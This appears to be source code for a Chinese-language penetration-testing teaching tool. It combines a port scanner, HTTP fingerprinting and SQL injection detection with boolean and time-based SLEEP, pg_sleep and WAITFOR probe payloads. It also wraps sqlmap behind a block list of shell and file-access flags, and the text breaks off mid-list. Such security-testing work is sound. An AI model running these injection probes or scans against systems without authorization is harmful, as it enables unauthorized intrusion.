#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# MiniRecon — 授权安全测试教学工具
# Copyright (C) 2026 Calvin
# SPDX-License-Identifier: GPL-3.0-or-later
#
# 本程序是自由软件：你可以依据 GNU GPL v3（或更新版本）再分发 / 修改；
# 不提供任何担保。详见根目录 LICENSE。

"""
MiniRecon — 简易渗透测试工具箱（单文件，仅标准库）

定位：把「侦察 → SQL 注入检测 → sqlmap 深挖」收进一个低门槛入口。
边界：默认只允许本机 / 内网目标；公网目标必须显式 --authorized 并手输主机名。
只做检测，不做系统接管、文件读写、数据拖库。

仅用于你拥有、或已获得书面授权的目标。
"""

from __future__ import annotations

import argparse
import base64
import concurrent.futures
import contextlib
import http.cookiejar
import io
import threading
import difflib
import hashlib
import html.parser
import ipaddress
import json
import os
import platform
import re
import shlex
import shutil
import socket
import sqlite3
import ssl
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

import i18n as _i18n
import uuid
from dataclasses import dataclass
from datetime import datetime
from pathlib import Path

VERSION = "2.0.0"

# 内置数据（词表、CVE 规则）与脚本同目录
_DATA_DIR = Path(__file__).resolve().parent / "data"
BASE_DIR = Path(os.environ.get("MINIRECON_HOME") or Path(__file__).resolve().parent)
REPORT_DIR = BASE_DIR / "reports"
LAB_APP = BASE_DIR / "lab" / "app.py"
UA = f"MiniRecon/{VERSION} (authorized-security-testing)"

# 工作流会临时把会话头放进线程本地，所有 http_request 自动带上；别的线程看不到。
_TLS = threading.local()

# ---------------------------------------------------------------- 输出

_COLOR = sys.stdout.isatty() and os.environ.get("NO_COLOR") is None
_HUMAN = True


def _c(code: str, text: str) -> str:
    return f"\033[{code}m{text}\033[0m" if _COLOR else text


def _log(prefix: str, color: str, message: str) -> None:
    print(_c(color, prefix) + message, file=sys.stderr, flush=True)


def info(message: str) -> None:
    _log("[*] ", "36", message)


def ok(message: str) -> None:
    _log("[+] ", "32", message)


def warn(message: str) -> None:
    _log("[!] ", "33", message)


def bad(message: str) -> None:
    _log("[-] ", "31", message)


def step(message: str) -> None:
    _log("\n▶ ", "1;36", message)


def _out(*args, **kwargs) -> None:
    """人类可读的结果输出；--json 时静默，保证 stdout 只有 JSON。"""
    if _HUMAN:
        print(*args, **kwargs)


# ---------------------------------------------------------------- 目标与授权

_PRIVATE_NETS = tuple(
    ipaddress.ip_network(net)
    for net in (
        "127.0.0.0/8",
        "10.0.0.0/8",
        "172.16.0.0/12",
        "192.168.0.0/16",
        "169.254.0.0/16",
        "::1/128",
        "fc00::/7",
        "fe80::/10",
    )
)


@dataclass
class Target:
    raw: str
    scheme: str
    host: str
    port: int | None
    path: str
    url: str


def parse_target(raw: str) -> Target:
    raw = (raw or "").strip()
    if not raw:
        raise SystemExit("目标不能为空")
    if "://" not in raw:
        raw = "http://" + raw
    parts = urllib.parse.urlsplit(raw)
    if not parts.hostname:
        raise SystemExit(f"无法解析目标：{raw}")
    scheme = (parts.scheme or "http").lower()
    if scheme not in ("http", "https"):
        raise SystemExit(f"暂不支持 {scheme}://，请用 http 或 https")
    host = parts.hostname
    netloc = host
    if parts.port:
        netloc = f"{host}:{parts.port}"
    url = urllib.parse.urlunsplit(
        (scheme, netloc, parts.path or "/", parts.query, "")
    )
    path = parts.path or "/"
    if parts.query:
        path = f"{path}?{parts.query}"
    return Target(raw=raw, scheme=scheme, host=host, port=parts.port, path=path, url=url)


def _resolve(host: str) -> str | None:
    try:
        infos = socket.getaddrinfo(host, None)
    except socket.gaierror:
        return None
    return infos[0][4][0] if infos else None


def is_local_target(host: str) -> bool:
    h = host.lower().strip("[]")
    if h in ("localhost", "0.0.0.0", "::") or h.endswith(".local") or h.endswith(".localhost"):
        return True
    ip = _resolve(h)
    if not ip:
        return False
    try:
        addr = ipaddress.ip_address(ip.split("%")[0])
    except ValueError:
        return False
    return any(addr in net for net in _PRIVATE_NETS)


def ensure_scope(target: Target, authorized: bool, yes: bool, action: str = "测试") -> None:
    """授权闸门：内网直接放行，公网必须显式授权。"""
    if is_local_target(target.host):
        return
    warn(f"目标 {target.host} 不是本机 / 内网地址。")
    if not authorized:
        bad("已拦截：对公网目标做安全测试必须有明确授权。")
        print(
            "    如果是你自己的资产：加 --authorized，并按提示输入主机名确认。\n"
            "    没有授权：用 `minirecon.py lab start` 开本地靶场练手。",
            file=sys.stderr,
        )
        raise SystemExit(2)
    if not yes:
        if not sys.stdin.isatty():
            bad("非交互环境：确认授权请同时加 --yes。")
            raise SystemExit(2)
        print(
            f'    为避免手滑，请原样输入目标主机名 "{target.host}" 以确认授权：',
            end="",
            file=sys.stderr,
            flush=True,
        )
        answer = sys.stdin.readline().strip()
        if answer != target.host:
            bad("输入不匹配，已取消。")
            raise SystemExit(2)
    ok(f"已记录授权声明：{action} {target.host}")


# ---------------------------------------------------------------- HTTP

@dataclass
class HttpResult:
    ok: bool
    status: int | None
    headers: dict
    body: str
    elapsed: float
    error: str | None = None
    url: str = ""


_SSL_CTX = ssl.create_default_context()
_SSL_CTX.check_hostname = False
_SSL_CTX.verify_mode = ssl.CERT_NONE
_OPENER = urllib.request.build_opener(
    urllib.request.ProxyHandler({}),  # 本地测试不走系统代理
    urllib.request.HTTPSHandler(context=_SSL_CTX),
)


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


_OPENER_NO_REDIRECT = urllib.request.build_opener(
    _NoRedirect(),
    urllib.request.ProxyHandler({}),
    urllib.request.HTTPSHandler(context=_SSL_CTX),
)


_HTTP_HEADERS: dict = {}
_HTTP_COOKIE: str = ""


def http_request(
    url: str,
    method: str = "GET",
    data: bytes | None = None,
    timeout: float = 10.0,
    extra_headers: dict | None = None,
    allow_redirects: bool = True,
    cookie: str = "",
) -> HttpResult:
    headers = {"User-Agent": UA, "Accept": "*/*", "Connection": "close"}
    session = dict(getattr(_TLS, "headers", None) or {})
    if session:
        if cookie:
            session.pop("Cookie", None)
        headers.update(session)
    if extra_headers:
        headers.update(extra_headers)
    if _HTTP_HEADERS:
        headers.update(_HTTP_HEADERS)
    if cookie or _HTTP_COOKIE:
        headers["Cookie"] = cookie or _HTTP_COOKIE
    request = urllib.request.Request(url, data=data, headers=headers, method=method)
    opener = _OPENER if allow_redirects else _OPENER_NO_REDIRECT
    started = time.time()
    try:
        with opener.open(request, timeout=timeout) as response:
            body = response.read(200_000).decode("utf-8", "replace")
            return HttpResult(True, response.status, dict(response.headers), body,
                              time.time() - started, None, url)
    except urllib.error.HTTPError as exc:
        try:
            body = exc.read(200_000).decode("utf-8", "replace")
        except Exception:
            body = ""
        return HttpResult(True, exc.code, dict(exc.headers or {}), body,
                          time.time() - started, None, url)
    except Exception as exc:  # 连接失败 / 超时 / SSL
        return HttpResult(False, None, {}, "", time.time() - started, str(exc), url)


# ---------------------------------------------------------------- 侦察

COMMON_PORTS = {
    21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 53: "dns",
    80: "http", 110: "pop3", 111: "rpcbind", 135: "msrpc", 139: "netbios",
    143: "imap", 443: "https", 445: "smb", 993: "imaps", 995: "pop3s",
    1433: "mssql", 1521: "oracle", 2049: "nfs", 2375: "docker", 3000: "dev-http",
    3306: "mysql", 3389: "rdp", 5432: "postgres", 5900: "vnc", 6379: "redis",
    8000: "http-alt", 8080: "http-proxy", 8443: "https-alt", 8888: "http-alt",
    9000: "php-fpm", 9200: "elasticsearch", 27017: "mongodb",
}


def parse_ports(spec: str | None) -> list:
    if not spec:
        return sorted(COMMON_PORTS)
    try:
        ports = set()
        for chunk in spec.split(","):
            chunk = chunk.strip()
            if not chunk:
                continue
            if "-" in chunk:
                left, right = chunk.split("-", 1)
                start, end = int(left), int(right)
                if start > end:
                    start, end = end, start
                ports.update(range(start, end + 1))
            else:
                ports.add(int(chunk))
    except ValueError:
        raise SystemExit(f"端口格式不对：{spec}（示例 80,443,8000-8100）")
    return sorted(p for p in ports if 1 <= p <= 65535)


def _scan_port(host: str, port: int, timeout: float):
    try:
        with socket.create_connection((host, port), timeout=timeout) as sock:
            banner = ""
            if port in (21, 22, 23, 25, 110, 143, 1433, 3306, 5432, 6379):
                try:
                    sock.settimeout(min(0.8, timeout))
                    banner = (
                        sock.recv(160)
                        .decode("utf-8", "replace")
                        .replace("\r", " ")
                        .replace("\n", " ")
                        .strip()[:90]
                    )
                except Exception:
                    pass
            return port, True, banner
    except Exception:
        return port, False, ""


def _page_title(body: str) -> str:
    match = re.search(r"<title[^>]*>(.*?)</title>", body, re.I | re.S)
    if not match:
        return ""
    return re.sub(r"\s+", " ", match.group(1)).strip()[:120]


def _tech_hints(body: str) -> list:
    text = body.lower()
    hints = []
    for marker, name in (
        ("wp-content", "WordPress"),
        ("__viewstate", "ASP.NET"),
        ("csrfmiddlewaretoken", "Django"),
        ("laravel", "Laravel"),
        ("/static/admin/", "Django admin"),
    ):
        if marker in text:
            hints.append(name)
    return hints


def scan_ports(host: str, ports: list, timeout: float) -> list:
    """并发 TCP connect 扫描，返回 [(port, banner)]。"""
    open_ports = []
    workers = min(256, max(8, len(ports)))
    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as pool:
        futures = [pool.submit(_scan_port, host, p, timeout) for p in ports]
        for future in concurrent.futures.as_completed(futures):
            port, is_open, banner = future.result()
            if is_open:
                open_ports.append((port, banner))
    return sorted(open_ports)


# ---------------------------------------------------------------- CVE 版本粗筛

def _parse_version(text: str) -> tuple:
    parts = []
    for piece in text.replace("p", ".").replace("-", ".").split("."):
        digits = "".join(ch for ch in piece if ch.isdigit())
        if digits:
            parts.append(int(digits))
    return tuple(parts)


def _version_in_range(version: tuple, rule: dict) -> bool:
    if not version:
        return False
    equal = [tuple(_parse_version(v)) for v in rule.get("eq", [])]
    if equal:
        return version in equal
    low = _parse_version(rule.get("min", "0"))
    high = _parse_version(rule.get("max", "9999"))
    return low < version < high if low else version < high


def _load_cve_rules() -> list:
    path = _DATA_DIR / "cve-fingerprints.json"
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return []
    rules = data.get("rules", [])
    return [rule for rule in rules if rule.get("pattern") and rule.get("cve")]


CVE_RULES = _load_cve_rules()


def cve_hints(*texts: str) -> list:
    """按版本号粗筛已知 CVE；只做提示，不做利用验证。"""
    blob = " ".join(text for text in texts if text)
    if not blob or not CVE_RULES:
        return []
    findings = []
    seen = set()
    for rule in CVE_RULES:
        match = re.search(rule["pattern"], blob, re.IGNORECASE)
        if not match:
            continue
        version_text = next((group for group in match.groups() if group), match.group(0))
        version = _parse_version(version_text)
        if not _version_in_range(version, rule):
            continue
        key = (rule["product"], rule["cve"])
        if key in seen:
            continue
        seen.add(key)
        findings.append({
            "type": "cve-hint",
            "severity": rule.get("severity", "medium"),
            "title": f"疑似 {rule['product']} {version_text} 命中 {rule['cve']}",
            "detail": f"{rule.get('summary', '')}（版本粗筛，未验证）",
            "product": rule["product"],
            "version": version_text,
            "cve": rule["cve"],
        })
    return findings


def fingerprint(url: str, timeout: float = 8.0) -> tuple[dict, list]:
    """HTTP 指纹 + 缺失安全头，返回 (info, findings)。"""
    info = {"url": url}
    findings = []
    response = http_request(url, timeout=timeout)
    if not response.ok:
        info["error"] = response.error
        return info, findings
    info.update(
        status=response.status,
        elapsed_ms=round(response.elapsed * 1000),
        bytes=len(response.body),
        title=_page_title(response.body),
        hints=_tech_hints(response.body),
        headers={k: v[:200] for k, v in response.headers.items()},
    )
    lowered = {k.lower(): v for k, v in response.headers.items()}
    missing = []
    if "content-security-policy" not in lowered:
        missing.append("Content-Security-Policy")
    if "x-frame-options" not in lowered:
        missing.append("X-Frame-Options")
    if "x-content-type-options" not in lowered:
        missing.append("X-Content-Type-Options")
    if url.lower().startswith("https") and "strict-transport-security" not in lowered:
        missing.append("HSTS")
    info["missing_headers"] = missing
    body_text = (response.body if isinstance(response.body, str)
                 else response.body.decode("utf-8", "ignore"))[:65536]
    cve_findings = cve_hints(
        _header(response, "server"),
        _header(response, "x-powered-by"),
        " ".join(info.get("hints") or []),
        body_text,
    )
    findings.extend(cve_findings)
    if missing:
        findings.append({
            "type": "missing-security-header",
            "severity": "low",
            "title": "缺少安全响应头",
            "detail": ", ".join(missing),
            "headers": missing,
        })
    return info, findings


def cmd_scan(args) -> None:
    target = parse_target(args.target)
    ensure_scope(target, args.authorized, args.yes, "侦察")

    step(f"目标侦察 {target.host}")
    ports = parse_ports(args.ports)
    if target.port and target.port not in ports:
        ports.append(target.port)
        ports.sort()
    info(f"TCP 端口扫描：{len(ports)} 个端口，单口超时 {args.timeout}s")

    open_ports = scan_ports(target.host, ports, args.timeout)
    if open_ports:
        _out(f"\n开放端口（{len(open_ports)}）：")
        for port, banner in open_ports:
            service = COMMON_PORTS.get(port, "unknown")
            _out(f"  {port:>5}/tcp  open  {service:<14}{banner}")
    else:
        warn("没有发现开放端口（目标可能不可达，或被防火墙过滤）")

    findings = [
        {"type": "open-port", "severity": "info", "title": f"开放端口 {port}/tcp",
         "detail": f"{COMMON_PORTS.get(port, 'unknown')} {banner}".strip(),
         "port": port, "service": COMMON_PORTS.get(port, "unknown"), "banner": banner}
        for port, banner in open_ports
    ]

    http_info = {}
    if target.scheme in ("http", "https"):
        step("HTTP 指纹")
        http_info, http_findings = fingerprint(target.url, timeout=max(args.timeout, 5.0))
        if "error" in http_info:
            bad(f"HTTP 请求失败：{http_info['error']}")
        else:
            _out(f"  URL      {target.url}")
            _out(f"  Status   {http_info['status']}  ({http_info['elapsed_ms']} ms, {http_info['bytes']} bytes)")
            if http_info.get("title"):
                _out(f"  Title    {http_info['title']}")
            for key in ("Server", "X-Powered-By", "Content-Type", "Set-Cookie"):
                if key in http_info["headers"]:
                    _out(f"  {key:<8} {http_info['headers'][key][:150]}")
            if http_info.get("hints"):
                _out(f"  Hints    {', '.join(http_info['hints'])}")
            if http_info.get("missing_headers"):
                _out(f"  缺失头   {', '.join(http_info['missing_headers'])}")
        findings.extend(http_findings)

    if args.json:
        print(json.dumps({"target": target.url, "findings": findings}, ensure_ascii=False, indent=2))
    observations = [
        ("port", str(port), f"{COMMON_PORTS.get(port, 'unknown')} {banner}".strip())
        for port, banner in open_ports
    ]
    if http_info and "error" not in http_info:
        for key in ("Server", "X-Powered-By"):
            if key in http_info["headers"]:
                observations.append(("http", key, http_info["headers"][key]))
        if http_info.get("title"):
            observations.append(("http", "Title", http_info["title"]))
    _assets_auto(target.host, "scan", observations)
    saved = save_report("scan", target.url, findings)
    ok(f"报告已保存：{saved}")


# ---------------------------------------------------------------- SQL 注入检测

SQL_ERROR_SIGNATURES = {
    "SQLite": [
        r"OperationalError", r"sqlite3?\.", r"unrecognized token",
        r"unterminated string", r'syntax error near "',
    ],
    "MySQL": [
        r"SQL syntax.*MySQL", r"Warning.*mysql_", r"MySqlException",
        r"check the manual that corresponds to your MySQL",
    ],
    "PostgreSQL": [
        r"PostgreSQL.*ERROR", r"pg_query\(\)", r"unterminated quoted string",
        r"psql:",
    ],
    "MSSQL": [
        r"Microsoft OLE DB Provider for SQL Server", r"Unclosed quotation mark",
        r"SqlException",
    ],
    "Oracle": [r"ORA-\d{5}", r"quoted string not properly terminated"],
}


def detect_sql_error(response: HttpResult) -> str | None:
    if not response.body:
        return None
    for database, patterns in SQL_ERROR_SIGNATURES.items():
        for pattern in patterns:
            if re.search(pattern, response.body, re.I):
                return f"{database} 错误特征（{pattern}）"
    return None


def _norm(text: str) -> str:
    text = re.sub(r"<!--.*?-->", " ", text, flags=re.S)
    return re.sub(r"\s+", " ", text).strip()


def _similarity(left: str, right: str) -> float:
    if not left or not right:
        return 0.0 if left != right else 1.0
    return difflib.SequenceMatcher(None, left, right, autojunk=False).ratio()


def _payloads(value: str, numeric: bool) -> dict:
    if numeric:
        return {
            "true": f"{value} OR 1=1",
            "false": f"{value} OR 1=2",
        }
    return {
        "true": f"{value}' OR '1'='1' -- ",
        "false": f"{value}' OR '1'='2' -- ",
    }


SLEEP_PAYLOADS = [
    ("MySQL", "{v}' AND SLEEP({n})-- -"),
    ("PostgreSQL", "{v}' AND pg_sleep({n})-- -"),
    ("MSSQL", "{v}';WAITFOR DELAY '0:0:{n}'-- -"),
]


def _time_based_confirm(get_response, base_value: str, timeout: float) -> tuple[bool, str]:
    """用 SLEEP 类 payload 二次确认：响应真的被拖住了才算。"""
    worked, notes = False, []
    sleep_for = 2
    for name, template in SLEEP_PAYLOADS:
        payload = template.format(v=base_value, n=sleep_for)
        started = time.time()
        response = get_response(payload)
        elapsed = time.time() - started
        if response.ok and elapsed >= sleep_for * 0.8:
            # 再打一次，排除偶发网络抖动
            started = time.time()
            second = get_response(payload)
            elapsed2 = time.time() - started
            if second.ok and elapsed2 >= sleep_for * 0.8:
                notes.append(f"{name} SLEEP({sleep_for}) 两次分别耗时 {elapsed:.1f}s / {elapsed2:.1f}s")
                worked = True
                break
    return worked, "；".join(notes)


def with_param(url: str, name: str, value: str) -> str:
    parts = urllib.parse.urlsplit(url)
    query = urllib.parse.parse_qs(parts.query, keep_blank_values=True)
    query[name] = [value]
    return urllib.parse.urlunsplit(
        (parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(query, doseq=True), parts.fragment)
    )


def run_sqli_checks(get_response, base_value: str, findings: list,
                    target: str, param: str, location: str, timeout: float = 8.0) -> None:
    """对一个参数做 error-based + boolean-based 检测。"""
    baseline = get_response(base_value)
    if not baseline.ok:
        warn(f"参数 {param} 基线请求失败：{baseline.error}")
        return

    # 1) 报错型：注入单引号 / 双引号，看回显有没有数据库错误特征
    for payload in (base_value + "'", base_value + '"'):
        response = get_response(payload)
        signature = detect_sql_error(response)
        if signature:
            findings.append({
                "type": "sqli-error",
                "severity": "high",
                "title": "SQL 注入（报错型）",
                "target": target,
                "location": location,
                "param": param,
                "payload": payload,
                "confidence": "high",
                "evidence": f"{signature}（HTTP {response.status}）",
                "detail": f"{location} 参数 {param}：{signature}",
            })
            confirmed, note = _time_based_confirm(get_response, base_value, timeout)
            finding = findings[-1]
            if confirmed:
                finding["confidence"] = "high"
                finding["evidence"] += f"；时间盲注二次确认：{note}"
                finding["detail"] += "（时间盲注已确认）"
            ok(f"命中 error-based：{param} → {signature}" + ("（时间盲注确认）" if confirmed else ""))
            return

    # 2) 布尔型：真条件返回多、假条件返回少
    variants = [False]
    if base_value.strip().isdigit():
        variants.append(True)
    for numeric in variants:
        probes = _payloads(base_value, numeric)
        true_res = get_response(probes["true"])
        false_res = get_response(probes["false"])
        if not (true_res.ok and false_res.ok):
            continue
        len_true, len_false = len(true_res.body), len(false_res.body)
        diff = abs(len_true - len_false)
        ratio = diff / max(len_true, len_false, 1)
        similarity = _similarity(_norm(true_res.body), _norm(false_res.body))
        if diff >= 120 and (ratio >= 0.10 or similarity < 0.92):
            findings.append({
                "type": "sqli-boolean",
                "severity": "medium",
                "title": "SQL 注入（布尔型）",
                "target": target,
                "location": location,
                "param": param,
                "payload": f'{probes["true"]}  vs  {probes["false"]}',
                "confidence": "medium",
                "evidence": (
                    f"真条件 {len_true}B / 假条件 {len_false}B，"
                    f"差异 {ratio:.0%}，相似度 {similarity:.2f}"
                ),
                "detail": f"{location} 参数 {param}：真/假条件响应差异 {ratio:.0%}",
            })
            confirmed, note = _time_based_confirm(get_response, base_value, timeout)
            if confirmed:
                findings[-1]["confidence"] = "high"
                findings[-1]["severity"] = "high"
                findings[-1]["evidence"] += f"；时间盲注二次确认：{note}"
                findings[-1]["detail"] += "（时间盲注已确认）"
            ok(f"命中 boolean-based：{param}（响应差异 {ratio:.0%}）"
               + ("，时间盲注确认" if confirmed else ""))
            return


class _FormParser(html.parser.HTMLParser):
    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.forms = []
        self._current = None

    def handle_starttag(self, tag, attrs):
        attributes = {key: (value or "") for key, value in attrs}
        if tag == "form":
            self._current = {
                "action": attributes.get("action", ""),
                "method": (attributes.get("method") or "get").lower(),
                "inputs": [],
            }
            self.forms.append(self._current)
        elif tag == "input" and self._current is not None:
            self._current["inputs"].append({
                "name": attributes.get("name", ""),
                "type": (attributes.get("type") or "text").lower(),
                "value": attributes.get("value", ""),
            })
        elif tag in ("textarea", "select") and self._current is not None:
            self._current["inputs"].append({
                "name": attributes.get("name", ""),
                "type": tag,
                "value": "",
            })

    def handle_startendtag(self, tag, attrs):
        self.handle_starttag(tag, attrs)

    def handle_endtag(self, tag):
        if tag == "form":
            self._current = None


def discover_forms(body: str, page_url: str) -> list:
    parser = _FormParser()
    try:
        parser.feed(body)
    except Exception:
        return []
    forms = []
    for form in parser.forms:
        if not any(item["name"] for item in form["inputs"]):
            continue
        form["page_url"] = page_url
        form["action_url"] = urllib.parse.urljoin(page_url, form["action"] or page_url)
        forms.append(form)
    return forms


def submit_form(form: dict, data: dict, timeout: float) -> HttpResult:
    if form["method"] == "post":
        return http_request(
            form["action_url"], "POST",
            urllib.parse.urlencode(data).encode("utf-8"), timeout,
            {"Content-Type": "application/x-www-form-urlencoded"},
        )
    parts = urllib.parse.urlsplit(form["action_url"])
    return http_request(
        urllib.parse.urlunsplit(
            (parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(data), parts.fragment)
        ),
        timeout=timeout,
    )


def test_form(form: dict, timeout: float, findings: list) -> None:
    inputs = [item for item in form["inputs"] if item["name"]]
    base_data = {}
    for item in inputs:
        base_data[item["name"]] = item["value"] or ("1" if item["type"] == "number" else "")
    fillable = (
        "text", "password", "search", "email", "url", "number", "tel", "textarea", ""
    )
    for item in inputs:
        if item["type"] not in fillable:
            continue
        name = item["name"]
        value = base_data[name] or "test"

        def get_response(payload, _name=name, _base=base_data):
            data = dict(_base)
            data[_name] = payload
            return submit_form(form, data, timeout)

        run_sqli_checks(get_response, value, findings,
                        form["action_url"], name, form["method"].upper(), timeout)


def sqli_scan(url: str, timeout: float = 8.0, include_forms: bool = True) -> list:
    """内置 SQLi 检测，返回 findings 列表。"""
    findings = []
    probe = http_request(url, timeout=timeout)
    if not probe.ok:
        raise SystemExit(f"无法访问目标：{url}（{probe.error}）")
    parts = urllib.parse.urlsplit(url)
    query = urllib.parse.parse_qs(parts.query, keep_blank_values=True)
    if query:
        for name, values in query.items():
            value = values[0]
            info(f"测试 GET 参数 {name} = {value!r}")

            def get_response(payload, _name=name):
                return http_request(with_param(url, _name, payload), timeout=timeout)

            run_sqli_checks(get_response, value, findings, url, name, "GET", timeout)
    else:
        info("URL 没有查询参数，接下来从页面里找表单")

    if include_forms:
        page = http_request(url, timeout=timeout)
        if page.ok:
            forms = discover_forms(page.body, url)
            if forms:
                for index, form in enumerate(forms, 1):
                    info(f"测试表单 #{index}  {form['method'].upper()}  {form['action_url']}")
                    test_form(form, timeout, findings)
            else:
                info("页面里没有发现表单")
        else:
            warn(f"页面拉取失败：{page.error}")
    return findings


def cmd_sqli(args) -> None:
    target = parse_target(args.url)
    ensure_scope(target, args.authorized, args.yes, "SQL 注入检测")
    step(f"SQL 注入检测 {target.url}")

    findings = sqli_scan(target.url, args.timeout, not args.no_forms)
    if not findings:
        warn("没有发现明确的 SQL 注入迹象（可换参数 / 加大 sqlmap 的 level 再试）")
    else:
        _out(f"\n发现 {len(findings)} 项 SQL 注入迹象：")
        for finding in findings:
            _out(f"  - [{finding['confidence']}] {finding['type']}  参数 {finding['param']} ({finding['location']})")
            _out(f"      {finding['evidence']}")
    if args.json:
        print(json.dumps({"target": target.url, "findings": findings}, ensure_ascii=False, indent=2))
    saved = save_report("sqli", target.url, findings)
    ok(f"报告已保存：{saved}")


# ---------------------------------------------------------------- sqlmap 封装

BLOCKED_SQLMAP_FLAGS = {
    "-u", "--url",
    "--os-shell", "--os-pwn", "--os-cmd", "--os-smbrelay", "--os-bof",
    "--file-read", "--file-write", "--file-dest",
    "--sql-shell", "--udf-inject", "--shared-lib",
    "--reg-read", "--reg-add", "--reg-del",
}


def find_sqlmap() -> list | None:
    executable = shutil.which("sqlmap")
    if executable:
        return [executable]
    local = BASE_DIR / "sqlmap" / "sqlmap.py"
    if local.exists():
        return [sys.executable, str(local)]
    return None


def cmd_sqlmap(args) -> None:
    target = parse_target(args.url)
    ensure_scope(target, args.authorized, args.yes, "sqlmap 检测")

    extra = shlex.split(args.args) if args.args else []
    blocked = [token for token in extra if token.split("=", 1)[0] in BLOCKED_SQLMAP_FLAGS]
    if blocked:
        bad(f"已拦截高风险参数：{', '.join(blocked)}")
        print("MiniRecon 只做检测，不做系统接管 / 文件读写；确需这些能力请直接用 sqlmap 原生命令。",
              file=sys.stderr)
        raise SystemExit(2)

    sqlmap = find_sqlmap()
    if not sqlmap:
        bad("没有找到 sqlmap。")
        print("安装方式（任选其一，装完重跑）：", file=sys.stderr)
        print("  brew install sqlmap", file=sys.stderr)
        print(
            f"  git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git {BASE_DIR / 'sqlmap'}",
            file=sys.stderr,
        )
        raise SystemExit(3)

    REPORT_DIR.mkdir(parents=True, exist_ok=True)
    output_dir = REPORT_DIR / "sqlmap"
    command = sqlmap + [
        "-u", target.url,
        "--batch", "--flush-session",
        "--output-dir", str(output_dir),
    ]
    if args.data:
        command += ["--data", args.data]
    if args.cookie:
        command += ["--cookie", args.cookie]
    if not any(token.startswith("--level") for token in extra):
        command += ["--level", str(args.level)]
    if not any(token.startswith("--risk") for token in extra):
        command += ["--risk", str(args.risk)]
    command += extra

    step("执行 sqlmap")
    print("$ " + " ".join(shlex.quote(part) for part in command), file=sys.stderr)
    code = subprocess.run(command).returncode
    if code == 0:
        ok(f"sqlmap 结束，输出目录：{output_dir}")
    else:
        warn(f"sqlmap 退出码 {code}，输出目录：{output_dir}")


# ---------------------------------------------------------------- 本地靶场

def cmd_lab(args) -> None:
    if not LAB_APP.exists():
        bad(f"找不到靶场文件：{LAB_APP}")
        raise SystemExit(1)
    if args.action == "reset":
        subprocess.run([sys.executable, str(LAB_APP), "--reset-only"], check=False)
        ok("靶场数据已重置。")
        return
    step(f"启动本地 SQL 注入靶场 http://127.0.0.1:{args.port}")
    print("只监听 127.0.0.1；Ctrl+C 停止。", file=sys.stderr)
    command = [sys.executable, str(LAB_APP), "--port", str(args.port)]
    if args.reset:
        command.append("--reset")
    try:
        subprocess.run(command)
    except KeyboardInterrupt:
        print("\n靶场已停止。", file=sys.stderr)


# ---------------------------------------------------------------- 报告

_REPORT_LOG: list = []  # 批量模式下记录本轮生成的报告路径


def save_report(kind: str, target: str, findings: list, meta: dict | None = None) -> str:
    REPORT_DIR.mkdir(parents=True, exist_ok=True)
    stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
    base = REPORT_DIR / f"{stamp}-{kind}"
    counter = 2
    while base.with_suffix(".json").exists():  # 同一秒内跑两次时别互相覆盖
        base = REPORT_DIR / f"{stamp}-{kind}-{counter}"
        counter += 1
    payload = {
        "tool": "MiniRecon",
        "version": VERSION,
        "time": datetime.now().isoformat(timespec="seconds"),
        "kind": kind,
        "target": target,
        "findings": findings,
        "meta": meta or {},
    }
    json_path = base.with_suffix(".json")
    json_path.write_text(json.dumps(payload, ensure_ascii=False, indent=2), encoding="utf-8")

    lines = [
        f"# MiniRecon {kind} 报告",
        "",
        f"- 目标：`{target}`",
        f"- 时间：{payload['time']}",
        f"- 发现：{len(findings)} 项",
        "",
    ]
    if findings:
        for index, finding in enumerate(findings, 1):
            lines.append(f"## {index}. {finding.get('type', 'finding')}")
            for key, value in finding.items():
                if key == "type":
                    continue
                lines.append(f"- {key}: {value}")
            lines.append("")
    else:
        lines.append("没有发现。")
    md_path = base.with_suffix(".md")
    md_path.write_text("\n".join(lines), encoding="utf-8")
    try:
        write_html_report(json_path)
    except Exception as exc:  # 报告渲染失败不该让检测结果丢失
        print(f"[warn] HTML 报告渲染失败：{exc}", file=sys.stderr)
    _REPORT_LOG.append(str(json_path))
    return str(json_path)


# ---------------------------------------------------------------- HTML 报告
#
# 每个报告除了 .json / .md，再落一份自包含的 .html：样式内联、不引任何外部资源，
# 双击就能看、能发给别人、能直接打印。用浅色而不是控制台的深色，因为报告的读者
# 通常在纸面、PDF 或别人的屏幕上。

_SEV_ORDER = ["high", "medium", "low", "info"]

# 报告文案集中在这里：加语言 = 加一个 key，别在模板里散落中文字面量。
_I18N = {
    "zh": {
        "title": "MiniRecon 检查报告",
        "target": "目标",
        "kind": "报告类型",
        "time": "生成时间",
        "count": "共 {n} 项",
        "none": "没有发现",
        "none_detail": "本次检查未命中规则。",
        "byline": "由 MiniRecon v{v} 生成 · 仅用于你拥有或已获得书面授权的目标。",
        "note": "本报告只记录检测结论，不含请求 / 响应原文。",
        "sev": {"high": "高危", "medium": "中危", "low": "低危", "info": "信息"},
        "targets": "按目标汇总",
        "findings": "发现",
        "changes": "资产变更",
        "spent": "耗时",
    },
    "en": {
        "title": "MiniRecon Assessment Report",
        "target": "Target",
        "kind": "Report type",
        "time": "Generated at",
        "count": "{n} findings",
        "none": "No findings",
        "none_detail": "Nothing matched in this run.",
        "byline": "Generated by MiniRecon v{v} · For systems you own or are authorized to test only.",
        "note": "This report records conclusions only; no request/response bodies are included.",
        "sev": {"high": "High", "medium": "Medium", "low": "Low", "info": "Info"},
        "targets": "Targets",
        "findings": "Findings",
        "changes": "Asset changes",
        "spent": "Took",
    },
}

LANG = (os.environ.get("MINIRECON_LANG") or "zh").lower()
if LANG not in _I18N:
    LANG = "zh"


def _esc(value) -> str:
    return html.escape(str(value), quote=True)


def _when(value) -> str:
    return _esc(str(value or "").replace("T", " "))


_FIX_RULES = [
    ("sqli", "参数化查询 / 预编译语句，不要拼 SQL 字符串", "sqli"),
    ("xss", "输出编码 + CSP；属性上下文还要闭合引号或事件属性", "xss"),
